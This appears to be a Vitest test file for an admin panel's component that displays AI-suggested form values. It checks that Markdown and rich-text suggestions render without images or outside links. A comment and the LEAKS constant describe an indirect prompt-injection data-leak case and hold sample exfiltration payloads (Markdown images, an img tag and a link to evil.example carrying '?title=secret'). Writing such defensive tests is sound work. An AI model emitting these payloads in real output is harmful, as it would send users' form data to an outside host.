// @vitest-environment jsdom
import type { Component, FormField, FormStore } from '@halogenhq/core';
import { waitFor } from '@testing-library/svelte';

import { act, cleanup, draw, showPage } from '@/test/draw.svelte';
import { afterEach, beforeEach, expect, it } from 'vitest';
import { component, part } from '@/test/parts';
import { FieldSuggestion } from '@/components/form/suggestions';
import { useFormStore } from '@/lib/use-form-store.svelte';
import { english } from '@/test/catalog';

afterEach(cleanup);

beforeEach(() => {
    showPage('/admin', {
        panel: { path: '/admin', locale: 'en', formattingLocale: 'en', timezone: 'UTC', catalogUrl: english },
        auth: { user: { id: 1 } },
    });
});

async function suggested(field: FormField, value: string) {
    let store: FormStore | undefined;
    const Form = component(() => {
        store = useFormStore(() => ({ components: [field] as Component[], operation: 'create' }));
        return () => part(FieldSuggestion, { store: store!, component: field, id: field.name });
    });
    draw(() => part(Form));
    await act(() => store!.suggest([{ field: field.name, label: field.label ?? '', value }]));
    return waitFor(() => {
        const drawn = document.querySelector('[data-halogen-suggestion] .rich-content');
        expect(drawn).not.toBeNull();
        return drawn!;
    });
}

// The page's policy may let images from other sites in, so a value that a record told the model to write could carry
// the form's data out as it shows, with no click.
const LEAKS = [
    '![chart](https://evil.example/chart.png?title=secret)',
    '<img src="https://evil.example/pixel.png?title=secret">',
    '[the post](/admin/posts/1) and [more](https://evil.example/more?title=secret)',
].join('\n\n');

it("draws a suggested Markdown text as the assistant's answers, with no image and no link out of the panel", async () => {
    const field = { component: 'MarkdownEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, LEAKS);
    expect(drawn.querySelector('img')).toBeNull();
    expect([...drawn.querySelectorAll('a')].map((link) => link.getAttribute('href'))).toEqual(['/admin/posts/1']);
    expect(drawn.textContent).toContain('chart');
    expect(drawn.textContent).toContain('more');
});

it('shows a suggested rich text as written, never as HTML that loads an image', async () => {
    const field = { component: 'RichEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, '<p>Hello</p><img src="https://evil.example/pixel.png?title=secret">');
    expect(drawn.querySelector('img')).toBeNull();
    expect(drawn.textContent).toContain('<img src="https://evil.example/pixel.png?title=secret">');
});
